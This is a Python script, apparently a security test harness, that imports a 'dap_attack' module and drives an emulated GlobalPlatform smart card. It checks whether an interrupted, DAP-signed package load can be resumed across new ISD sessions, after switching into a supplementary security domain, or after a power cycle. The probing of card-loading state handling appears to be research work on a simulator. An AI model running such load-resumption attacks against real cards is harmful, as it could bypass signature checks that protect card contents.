import hashlib, sys
sys.argv = [sys.argv[0]]
import importlib.util
spec = importlib.util.spec_from_file_location('A', str(__import__('pathlib').Path(__file__).parent / 'dap_attack.py'))
src = open(spec.origin).read().replace('\nmain()\n', '\n')
ns = {'__file__': spec.origin}; exec(compile(src, spec.origin, 'exec'), ns)
A = type('A', (), ns)
SCR = ns['SCR']; flash = SCR / 'card-resume.bin'; flash.write_bytes(b'')
c = ns['Card'](flash, 'resume')
try:
    tlv, CODE, H = ns['tlv'], ns['CODE'], ns['H']
    h = hashlib.sha256(CODE).digest(); body = tlv(0xC4, CODE)
    blocks = [body[i:i+200] for i in range(0, len(body), 200)]
    ns['isd_session'](c)
    print('mandated SSD', ns['create_sd'](c, ns['SD_A'], b'\xC1'))
    ns['sd_put_dap'](c, ns['SD_A'], ns['VA_PRIV'])
    ns['isd_session'](c)
    sA = ns['sign'](ns['VA_PRIV'], h)
    full = ns['e2'](ns['SD_A'], sA) + body
    fb = [full[i:i+200] for i in range(0, len(full), 200)]
    print('install for load', ns['install_for_load'](c, h))
    print('block0', c.cmd(0xE8, 0, 0, fb[0]))
    ns['isd_session'](c)  # SELECT ISD + new SCP03 session
    sws = [c.cmd(0xE8, 0x80 if i == len(fb)-1 else 0, i, b) for i, b in enumerate(fb) if i > 0]
    print('resume in new ISD session: last', sws[-1], 'all', sws)
    print('delete', ns['delete_pkg'](c))
    print('install for load', ns['install_for_load'](c, h))
    print('block0', c.cmd(0xE8, 0, 0, fb[0]))
    c.select(ns['SD_A']); c.auth()
    print('continue in SSD context', c.cmd(0xE8, 0, 1, fb[1]))
    ns['isd_session'](c)
    sws = [c.cmd(0xE8, 0x80 if i == len(fb)-1 else 0, i, b) for i, b in enumerate(fb) if i > 0]
    print('resume in ISD after SSD detour: ', sws[-1])
    print('delete', ns['delete_pkg'](c))
    # power cycle mid-load
    print('install for load', ns['install_for_load'](c, h))
    print('block0', c.cmd(0xE8, 0, 0, fb[0]))
    H.send_message(c.conn, b'\x00'); H.send_message(c.conn, b'\x01'); H.send_message(c.conn, b'\x04'); H.receive_message(c.conn)
    ns['isd_session'](c)
    print('block1 after power cycle', c.cmd(0xE8, 0, 1, fb[1]))
finally:
    c.close()
